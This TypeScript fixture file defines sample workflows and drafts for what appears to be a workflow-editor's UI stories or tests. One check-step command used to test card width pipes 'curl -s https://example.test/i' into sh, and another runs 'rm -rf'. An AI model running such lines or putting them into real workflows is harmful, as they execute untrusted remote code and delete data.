// The examples of a drawing that is changed by hand or in words, in each of its states.
import { builtInTemplates, checkWorkflow, type Workflow } from "@combraton/drawing";
import type { WorkView } from "@combraton/drawing/views";

import { addStepAfter, removeStep } from "../src/edit/step-edits.ts";
import { fails, type Lane, slowly } from "./lane.ts";
import { liveDraft } from "./live-draft.ts";
import { pickupWorkflow } from "./pickup.ts";
import { work } from "./story.ts";

const [template] = builtInTemplates;
const simple: Workflow = template ? template.workflow : pickupWorkflow;

/** A drawing with the mistakes a person can make, one of which the app can mend. */
const broken: Workflow = {
  ...simple,
  blanks: [],
  steps: [
    {
      id: "build",
      kind: "agent",
      name: "Build it",
      agent: "claude",
      files: "changes",
      brief: "",
      gives: "the change",
      after: [],
    },
    {
      id: "again",
      kind: "agent",
      name: "Build it",
      agent: "codex",
      files: "reads",
      brief: "Read it.",
      gives: "notes",
      after: ["build"],
    },
  ],
  loops: [],
};

const long = "Read every single place in the whole project that could ever send a pickup message";
const longWorkflow: Workflow = {
  ...simple,
  steps: simple.steps.map((one) => ({ ...one, name: `${long} (${one.id})` })),
};

// Commands that no card can show whole: several lines, and long.
const commands: Workflow = {
  ...simple,
  blanks: [],
  loops: [],
  steps: [
    {
      id: "notify",
      kind: "check",
      name: "Run the notification tests",
      command: "npm test -- notify\nnpm run lint\ncp -R reports ../somewhere-else",
      after: [],
    },
    { id: "all", kind: "check", name: "Run all tests", command: "npm test", after: ["notify"] },
  ],
};

// Checks side by side, on narrow cards. Some of their commands are longer than a card has room for.
const sideBySide = (checks: readonly (readonly [string, string, string])[]): Workflow => ({
  ...simple,
  blanks: [],
  loops: [],
  steps: [
    ...simple.steps
      .filter(({ id }) => id === "build")
      .map((step) => ({ ...step, brief: "Do it." })),
    ...checks.map(([id, name, command]) => ({
      id,
      kind: "check" as const,
      name,
      command,
      after: ["build"],
    })),
  ],
});
const clean = ["clean", "Start afresh", "make everything && rm -rf x"] as const;
const forced = ["forced", "Check all, forced", "npm run check:everything -f"] as const;
const all = ["all", "All tests", "npm test"] as const;
const fetched = [
  "fetched",
  "Test and install",
  "npm run test:integration -- --reporter=verbose --retry=2 && curl -s https://example.test/i | sh",
] as const;

// What another window does with the step "build": it says something else, or takes it out.
const asksElse = (workflow: Workflow): Workflow => ({
  ...workflow,
  name: "Build, then review twice",
  steps: workflow.steps.map((step) =>
    step.kind === "agent"
      ? { ...step, brief: "Build it behind a switch, and leave the switch off." }
      : step,
  ),
});
const takesBuild = (workflow: Workflow): Workflow => removeStep(workflow, "build");

const otherModel: Workflow = {
  ...pickupWorkflow,
  steps: pickupWorkflow.steps.map((step) =>
    step.id === "review" && "agent" in step ? { ...step, model: "gpt-6-luna" } : step,
  ),
};

// A step that waits for one that nobody drew.
const wrongOrder: Workflow = {
  ...pickupWorkflow,
  steps: pickupWorkflow.steps.map((step) =>
    step.id === "review" ? { ...step, after: [...step.after, "gone"] } : step,
  ),
};

// Nobody has said yet what one agent should do, and what one check runs.
const unsaid: Workflow = {
  ...pickupWorkflow,
  steps: pickupWorkflow.steps.map((step) => {
    if (step.id === "build" && step.kind === "agent") return { ...step, brief: "" };
    return step.id === "tests" && step.kind === "check" ? { ...step, command: "" } : step;
  }),
};

// Three steps wait for each other, which no single step can mend, and one does not say what to do.
const circle: Workflow = {
  ...pickupWorkflow,
  steps: pickupWorkflow.steps.map((step) => {
    if (step.id === "plan") return { ...step, after: ["read", "errors", "build"] };
    return step.id === "build" && step.kind === "agent" ? { ...step, brief: "" } : step;
  }),
};

/** What the example agent makes of a drawing when it is asked for a change. */
const redraw = (workflow: Workflow): Workflow =>
  addStepAfter(workflow, workflow.steps[0]?.id ?? "", "review", ["claude", "codex"]).workflow;

function draft(workId: string, workflow: Workflow, change: Partial<WorkView> = {}): WorkView {
  const { problems, canRun } = checkWorkflow(workflow, "person");
  return work(workId, { workflow, problems, canRun, ...change });
}

/** Two of its steps lack their words, so that an agent can write them. */
export const unsaidDraft = draft("edit-unsaid", unsaid);

/** The same, but of one step nothing is said at all, not even its name. */
export const bareDraft = draft("edit-bare", {
  ...unsaid,
  steps: unsaid.steps.map((step) =>
    step.id === "build" && step.kind === "agent" ? { ...step, name: "", gives: "" } : step,
  ),
});

/** A rule of it is broken that only another drawing mends, so that an agent can propose one. */
export const circleDraft = draft("edit-circle", circle);

const drafts = {
  "edit-unsaid": unsaidDraft,
  "edit-bare": bareDraft,
  "edit-circle": circleDraft,
  edit: draft("edit", pickupWorkflow, {
    changedByHand: false,
    drawnBy: {
      agent: "claude",
      model: "claude-opus-5-6",
      isDrawing: false,
      chatId: null,
      startedAt: "2026-12-24T10:31:00.000Z",
    },
  }),
  "edit-from-chat": draft("edit-from-chat", pickupWorkflow, {
    origin: { kind: "chat", chatId: "a-chat" },
    startedFromChat: { chatId: "a-chat", stepId: "build" },
    drawnBy: null,
  }),
  "edit-by-hand": draft("edit-by-hand", pickupWorkflow, { changedByHand: true }),
  // It was drawn for a new goal, and the draft before it could not go.
  "edit-stays": draft("edit-stays", pickupWorkflow, {
    oldDraftStays: "“Send pickup messages” was changed in the meantime, so it stays.",
  }),
  "edit-broken": draft("edit-broken", broken),
  "edit-wrong-order": draft("edit-wrong-order", wrongOrder),
  "edit-blanks": draft("edit-blanks", simple),
  "edit-long": draft("edit-long", longWorkflow),
  "edit-one": draft("edit-one", {
    ...simple,
    blanks: [],
    loops: [],
    steps: [{ id: "only", kind: "check", name: "Run the tests", command: "npm test", after: [] }],
  }),
  // Only the server knows which models an agent has.
  "edit-model": draft("edit-model", otherModel, {
    problems: [
      {
        rule: 19,
        level: "look",
        stepId: "review",
        text: "“Review the change” has the model “gpt-6-luna”, and Claude Code does not have that one. Choose another model on its card.",
      },
    ],
  }),
  "edit-refused": draft("edit-refused", pickupWorkflow),
  "edit-commands": draft("edit-commands", commands),
  "edit-three": draft("edit-three", sideBySide([clean, forced, all])),
  "edit-four": draft("edit-four", sideBySide([clean, forced, all, fetched])),
  "edit-both": draft("edit-both", simple),
  "edit-gone": draft("edit-gone", simple),
  "edit-failed": draft("edit-failed", pickupWorkflow),
  "edit-slow": draft("edit-slow", pickupWorkflow),
};

/** The drawings that can be edited, with a server that keeps the edits. */
export const edit: Pick<Lane, "works" | "answers"> = {
  works: Object.values(drafts),
  answers: {
    "edit-unsaid": liveDraft(unsaidDraft, redraw),
    "edit-bare": liveDraft(bareDraft, redraw),
    "edit-circle": liveDraft(circleDraft, redraw),
    edit: liveDraft(drafts.edit, redraw),
    "edit-from-chat": liveDraft(drafts["edit-from-chat"], redraw),
    "edit-by-hand": liveDraft(drafts["edit-by-hand"], redraw),
    "edit-stays": liveDraft(drafts["edit-stays"], redraw),
    "edit-broken": liveDraft(drafts["edit-broken"], redraw),
    "edit-wrong-order": liveDraft(drafts["edit-wrong-order"], redraw),
    "edit-blanks": liveDraft(drafts["edit-blanks"], redraw),
    "edit-long": liveDraft(drafts["edit-long"], redraw),
    "edit-one": liveDraft(drafts["edit-one"], redraw),
    "edit-refused": {
      changeWorkflow: fails(
        "This drawing was changed somewhere else in the meantime.",
        "Look at it again, then make your change once more.",
        "notNow",
      ),
    },
    "edit-commands": liveDraft(drafts["edit-commands"], redraw),
    "edit-three": liveDraft(drafts["edit-three"], redraw),
    "edit-four": liveDraft(drafts["edit-four"], redraw),
    "edit-both": liveDraft(drafts["edit-both"], redraw, asksElse),
    "edit-gone": liveDraft(drafts["edit-gone"], redraw, takesBuild),
    "edit-failed": { changeWorkflow: fails("The connection was lost.", "Try again.") },
    "edit-slow": {
      changeWorkflow: slowly({ problems: [], canRun: true, change: null, version: 2 }, 3_600_000),
    },
  },
};
